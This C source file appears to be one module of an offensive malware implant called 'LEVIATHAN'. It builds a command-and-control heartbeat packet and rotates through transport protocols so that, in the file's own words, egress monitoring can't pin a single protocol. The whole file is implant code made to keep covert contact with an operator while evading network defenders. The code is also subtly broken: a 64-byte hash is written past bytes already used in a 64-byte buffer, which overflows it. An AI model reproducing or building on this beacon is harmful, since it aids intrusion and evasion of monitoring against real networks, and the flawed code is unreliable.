/*
 * LEVIATHAN — DARKNET C2 (Tier 3, Offense)
 * Moving-picture heartbeat over every supported transport. Rotates
 * the first-tried protocol by tick so egress monitoring can't pin a
 * single protocol. The heartbeat is already encrypted+signed by
 * lv_c2_send, so the trailing SHA3-512 is redundancy for the operator.
 *
 * Heartbeat layout (≤64 bytes):
 *   [0xD2C2][u32 node_id][u64 now][u8 mode][u8 threat*255][SHA3-512]
 */

#include "../include/roles.h"

void lv_role_darknet_c2(void) {
    u8 hb[64];
    u32 p = 0;
    *(u32 *)(hb + p) = 0xD2C2;            p += 4;
    *(u32 *)(hb + p) = g_state.node_id;   p += 4;
    u64 now = GetTickCount64();
    *(u64 *)(hb + p) = now;              p += 8;
    hb[p++] = (u8)g_state.mode;
    float t = g_state.threat_level;
    if (t < 0.0f) t = 0.0f; if (t > 1.0f) t = 1.0f;
    hb[p++] = (u8)(t * 255.0f);

    sha3_512(hb, p, hb + p);

    static u32 rotation;
    rotation = (rotation + 1) % PROTO_COUNT;
    Protocol first = (Protocol)rotation;

    if (!lv_connect_protocol(first, hb, sizeof(hb))) {
        lv_c2_send(hb, sizeof(hb));
    }

    g_state.last_beacon = now;
    InterlockedIncrement((volatile LONG *)&g_state.beacon_count);
}
